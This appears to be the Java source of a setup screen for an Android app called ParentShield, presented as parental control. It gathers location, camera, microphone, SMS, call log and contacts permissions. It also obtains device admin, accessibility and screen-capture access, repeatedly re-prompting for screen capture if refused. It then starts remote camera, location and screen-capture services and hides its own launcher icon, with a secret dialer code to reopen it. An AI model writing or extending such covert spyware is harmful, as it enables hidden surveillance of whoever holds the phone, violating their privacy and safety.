package com.parentshield.child.activities;

import android.app.Activity;
import android.app.AppOpsManager;
import android.app.admin.DevicePolicyManager;
import android.content.*;
import android.content.pm.PackageManager;
import android.media.projection.MediaProjectionManager;
import android.net.Uri;
import android.os.*;
import android.provider.Settings;
import android.util.Log;
import android.view.View;
import android.widget.*;
import com.google.firebase.auth.FirebaseAuth;
import com.google.firebase.database.*;
import com.parentshield.child.R;
import com.parentshield.child.receivers.DeviceAdminReceiver;
import com.parentshield.child.services.*;
import java.util.UUID;

/**
 * SETUP ACTIVITY
 * - Secret dialer code *#1234# से खुलती है
 * - सारी permissions एक बार मांगती है
 * - फिर hide हो जाती है
 * - Services start करती है
 */
public class SetupActivity extends Activity {

    private static final int REQ_DEVICE_ADMIN = 10;
    private static final int REQ_MEDIA_PROJ   = 11;
    private static final int REQ_PERMISSIONS   = 12;

    private TextView statusTv;
    private Button actionBtn;
    private MediaProjectionManager projMgr;
    private boolean projGranted = false;
    private DatabaseReference dbRef;
    private String deviceId;

    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);

        // Secret code check
        Intent intent = getIntent();
        if (Intent.ACTION_VIEW.equals(intent.getAction())) {
            Uri data = intent.getData();
            if (data != null && data.getSchemeSpecificPart().contains("1234")) {
                // Secret unlock — show setup
                showSetup();
                return;
            }
        }

        // Normal launch — check if already setup
        boolean setup = getSharedPreferences("ps", MODE_PRIVATE).getBoolean("setup_done", false);
        if (setup) {
            startAllServices();
            finish();
            return;
        }

        // First time — show setup
        showSetup();
    }

    private void showSetup() {
        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setPadding(48, 80, 48, 48);
        layout.setBackgroundColor(0xFF0D1117);

        TextView title = new TextView(this);
        title.setText("ParentShield Setup");
        title.setTextSize(22); title.setTextColor(0xFFE6EDF3);
        title.setTypeface(null, android.graphics.Typeface.BOLD);
        layout.addView(title);

        statusTv = new TextView(this);
        statusTv.setText("\nSb permissions grant karo:");
        statusTv.setTextColor(0xFF8B949E); statusTv.setTextSize(14);
        layout.addView(statusTv);

        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1,-2);
        lp.setMargins(0,32,0,0);

        actionBtn = new Button(this);
        actionBtn.setText("Setup Shuru Karo");
        actionBtn.setBackgroundColor(0xFF2563EB);
        actionBtn.setTextColor(0xFFFFFFFF);
        actionBtn.setLayoutParams(lp);
        actionBtn.setOnClickListener(v -> startSetupFlow());
        layout.addView(actionBtn);

        setContentView(layout);
        projMgr = (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
    }

    private void startSetupFlow() {
        actionBtn.setEnabled(false);
        actionBtn.setText("Processing...");
        // Step 1: Runtime permissions
        requestPermissionsAll();
    }

    private void requestPermissionsAll() {
        String[] perms = {
            android.Manifest.permission.ACCESS_FINE_LOCATION,
            android.Manifest.permission.ACCESS_BACKGROUND_LOCATION,
            android.Manifest.permission.CAMERA,
            android.Manifest.permission.RECORD_AUDIO,
            android.Manifest.permission.READ_CALL_LOG,
            android.Manifest.permission.READ_SMS,
            android.Manifest.permission.READ_CONTACTS,
            android.Manifest.permission.READ_EXTERNAL_STORAGE
        };
        requestPermissions(perms, REQ_PERMISSIONS);
    }

    @Override public void onRequestPermissionsResult(int req, String[] perms, int[] results) {
        if (req == REQ_PERMISSIONS) {
            statusTv.setText("\nPermissions done. Device Admin grant karo...");
            requestDeviceAdmin();
        }
    }

    private void requestDeviceAdmin() {
        ComponentName admin = new ComponentName(this, DeviceAdminReceiver.class);
        DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
        if (!dpm.isAdminActive(admin)) {
            Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
            i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Required for security features");
            startActivityForResult(i, REQ_DEVICE_ADMIN);
        } else {
            requestAccessibility();
        }
    }

    private void requestAccessibility() {
        statusTv.setText("\nAccessibility Service enable karo...");
        Intent i = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
        startActivity(i);
        // Check after 3 seconds
        new Handler().postDelayed(this::requestUsageAccess, 3000);
    }

    private void requestUsageAccess() {
        statusTv.setText("\nUsage Access enable karo...");
        AppOpsManager aom = (AppOpsManager) getSystemService(APP_OPS_SERVICE);
        int mode = aom.checkOpNoThrow(AppOpsManager.OPSTR_GET_USAGE_STATS, Process.myUid(), getPackageName());
        if (mode != AppOpsManager.MODE_ALLOWED) {
            startActivity(new Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS));
        }
        new Handler().postDelayed(this::requestScreenCapture, 3000);
    }

    private void requestScreenCapture() {
        statusTv.setText("\nScreen Capture permission — SIRF EK BAAR!");
        // MediaProjection permission — ek baar maango, token save karo
        startActivityForResult(projMgr.createScreenCaptureIntent(), REQ_MEDIA_PROJ);
    }

    @Override protected void onActivityResult(int req, int res, Intent data) {
        super.onActivityResult(req, res, data);
        if (req == REQ_DEVICE_ADMIN && res == RESULT_OK) {
            requestAccessibility();
        } else if (req == REQ_MEDIA_PROJ && res == RESULT_OK) {
            // Screen capture token save — DOBARA NAHI MAANGENGE
            projGranted = true;
            ScreenCaptureService.resultCode = res;
            ScreenCaptureService.resultData = data;
            statusTv.setText("\nSab ho gaya! Firebase connect ho raha hai...");
            finalSetup();
        } else if (req == REQ_MEDIA_PROJ) {
            // User denied — phir try
            new Handler().postDelayed(this::requestScreenCapture, 1000);
        }
    }

    private void finalSetup() {
        // Firebase login (anonymous)
        FirebaseAuth.getInstance().signInAnonymously().addOnCompleteListener(task -> {
            if (task.isSuccessful()) {
                deviceId = UUID.randomUUID().toString().substring(0,8);
                getSharedPreferences("ps", MODE_PRIVATE).edit()
                    .putString("device_id", deviceId)
                    .putBoolean("setup_done", true)
                    .apply();

                // Register device in Firebase
                dbRef = FirebaseDatabase.getInstance().getReference("devices/" + deviceId);
                dbRef.child("name").setValue(Build.MODEL);
                dbRef.child("brand").setValue(Build.BRAND);
                dbRef.child("android").setValue(Build.VERSION.RELEASE);
                dbRef.child("setup_time").setValue(System.currentTimeMillis());
                dbRef.child("online").setValue(true);

                statusTv.setText("\n✅ Setup Complete! App ab background mein chalega.");
                actionBtn.setText("Done");
                actionBtn.setEnabled(true);
                actionBtn.setOnClickListener(v -> {
                    startAllServices();
                    // App icon hide karo launcher se
                    hideAppIcon();
                    finish();
                });
            }
        });
    }

    private void startAllServices() {
        startService(new Intent(this, LocationService.class));
        startService(new Intent(this, AliveKeeperService.class));
        startService(new Intent(this, RemoteCameraService.class));
        // Screen capture sirf agar permission mili ho
        if (ScreenCaptureService.resultData != null) {
            startService(new Intent(this, ScreenCaptureService.class));
        }
    }

    private void hideAppIcon() {
        // Launcher se icon hatao
        PackageManager pm = getPackageManager();
        pm.setComponentEnabledSetting(
            new ComponentName(this, SetupActivity.class),
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            PackageManager.DONT_KILL_APP
        );
    }
}